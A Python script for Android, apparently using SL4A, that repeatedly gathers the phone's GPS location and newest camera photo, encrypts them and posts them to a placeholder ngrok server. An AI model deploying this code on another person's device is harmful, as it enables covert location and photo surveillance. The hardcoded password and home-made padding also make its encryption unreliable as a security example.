import time
import android
import requests
import hashlib
import pyaes
import os
import json
import traceback
import base64
from io import BytesIO
from PIL import Image

def resize_image_base64(image_b64, target_width=320, quality=35):
    try:
        # Decode input base64 to bytes
        img_data = base64.b64decode(image_b64)
        img = Image.open(BytesIO(img_data))

        # Convert to RGB if not already
        if img.mode != "RGB":
            img = img.convert("RGB")

        # Resize while maintaining aspect ratio
        w_percent = target_width / float(img.size[0])
        target_height = int((float(img.size[1]) * float(w_percent)))
        img = img.resize((target_width, target_height))

        # Save to buffer as JPEG
        buffer = BytesIO()
        img.save(buffer, format="JPEG", quality=quality, optimize=True)
        buffer.seek(0)

        # Encode resized image to base64
        resized_b64 = base64.b64encode(buffer.read()).decode("utf-8")
        return resized_b64

    except Exception as e:
        print("Image resize error:", e)
        return image_b64  # fallback to original if error

# ==== CONFIG ====

PASSWORD = "Password"
API_ENDPOINT = "https://your-ngrok-server.ngrok-free.app/api"
REPEAT_TIMES = 5
SLEEP_SECONDS = 60
PHOTO_DIR = "/sdcard/DCIM/Camera"
SENT_LOG_PATH = "encrypted_sent_photos.log"

# ==== KEY DERIVATION ====

def derive_key(password):
    return hashlib.sha256(password.encode('utf-8')).digest()[:16]

# ==== PADDING ====

def simple_pad(text):
    pad_len = 16 - (len(text) % 16)
    return text + ("*" * pad_len)

def simple_unpad(text):
    return text.rstrip("*")

# ==== PHOTO HELPERS ====

def get_last_photo_path(photo_dir=PHOTO_DIR):
    try:
        files = [os.path.join(photo_dir, f) for f in os.listdir(photo_dir)]
        photos = [f for f in files if f.lower().endswith(('.jpg', '.jpeg', '.png'))]
        if not photos:
            return None
        photos.sort(key=lambda x: os.path.getmtime(x), reverse=True)
        return photos[0]
    except Exception as e:
        print("Error accessing photos:", e)
        return None

def file_hash(path):
    h = hashlib.sha256()
    with open(path, 'rb') as f:
        while True:
            chunk = f.read(8192)
            if not chunk:
                break
            h.update(chunk)
    return h.hexdigest()

# ==== ENCRYPTION ====

def encrypt_aes_cbc(data_bytes, key, iv):
    padded = simple_pad(data_bytes.decode()).encode()
    aes = pyaes.Encrypter(pyaes.AESModeOfOperationCBC(key, iv))
    ciphertext = aes.feed(padded)
    ciphertext += aes.feed()
    return ciphertext

# ==== MAIN ====

def main():
    key = derive_key(PASSWORD)
    droid = android.Android()

    sent_hashes = set()
    if os.path.exists(SENT_LOG_PATH):
        with open(SENT_LOG_PATH, 'r') as f:
            sent_hashes = set(line.strip() for line in f.readlines())
    droid.startLocating()
    for i in range(REPEAT_TIMES):
        try:
            # Start locating
            droid.eventClear('location')
            location = None
            for _ in range(9):
                droid.eventWaitFor('location', 10000)
                loc_res = droid.readLocation().result
                if loc_res and 'gps' in loc_res:
                    location = loc_res['gps']
                    print("Got location:", location)
                    break
                elif loc_res and 'network' in loc_res:
                    location = loc_res['network']
                    print("Got network location fallback:", location)
                    break
            if not location:
                print("No GPS location found.")
                location = {}

            # Get last photo info
            photo_path = get_last_photo_path()
            image_data_b64 = None
            if photo_path:
                photo_hash = file_hash(photo_path)
                print("Last photo:", photo_path, "Hash:", photo_hash)
                if photo_hash not in sent_hashes:
                    with open(photo_path, 'rb') as f:
                        image_bytes = f.read()
                    image_data_b64 = base64.b64encode(image_bytes).decode('utf-8')
                else:
                    print("Photo already sent.")
            else:
                print("No photo found.")

            # Prepare JSON message
            if image_data_b64:
                image_data_b64 = resize_image_base64(image_data_b64)
            message = {
                "location": location,
                "image": image_data_b64
            }
            message_bytes = json.dumps(message).encode('utf-8')

            # Generate random IV
            iv = os.urandom(16)

            # Encrypt message
            ciphertext = encrypt_aes_cbc(message_bytes, key, iv)

            # Final payload: IV + ciphertext (hex encoded)
            payload = {
                "data": (iv + ciphertext).hex()
            }
            if location:
                print(f"Sending data iteration {i+1} to {API_ENDPOINT}...")
                resp = requests.post(API_ENDPOINT, json=payload, timeout=15)
                print("Response status:", resp.status_code, resp.text)
                if photo_path and resp.status_code == 200:
                    photo_hash = file_hash(photo_path)
                    if photo_hash not in sent_hashes:
                        print("Sent image:", photo_hash)
                        sent_hashes.add(photo_hash)
                        with open(SENT_LOG_PATH, 'a') as f:
                            f.write(photo_hash + "\n")

        except Exception:
            print("Error during iteration", i + 1)
            print(traceback.format_exc())

        if i < REPEAT_TIMES - 1:
            print(f"Sleeping {SLEEP_SECONDS} seconds before next iteration...")
            time.sleep(SLEEP_SECONDS)
    droid.stopLocating()
if __name__ == "__main__":
    main()